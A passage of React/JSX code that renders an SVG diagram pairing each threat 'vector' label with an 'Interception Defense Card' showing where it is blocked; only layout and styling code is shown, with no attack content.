          <text x="32" y={t.y + 47} fill="var(--color-text-muted)" fontSize="9.4" fontFamily={FONT}>
            {t.vector}
          </text>

          {/* Connector */}
          <line
            x1="340"
            y1={t.y + 31}
            x2="370"
            y2={t.y + 31}
            stroke={muted}
            strokeWidth="1.6"
            markerEnd={`url(#${arrMuted})`}
          />

          {/* Right: Interception Defense Card */}
          <rect x="376" y={t.y} width="524" height="62" rx="13" fill="var(--color-bg-nested)" />
          <rect x="376" y={t.y} width="4.5" height="62" rx="2" fill={t.toneColor} />
          <rect x="394" y={t.y + 11} width="96" height="20" rx="10" fill={t.toneSoft} />
          <text
            x="442"
            y={t.y + 24.5}
            textAnchor="middle"
            fill={t.toneColor}
            fontSize="9.4"
            fontWeight="800"
            fontFamily={FONT}
          >
            {t.blockedAt}
          </text>
          <text x="394" y={t.y + 48} fill="var(--color-text-secondary)" fontSize="10" fontWeight="600" fontFamily={FONT}>
            {t.detail}
          </text>
        </g>
      ))}
    </svg>
  );
}
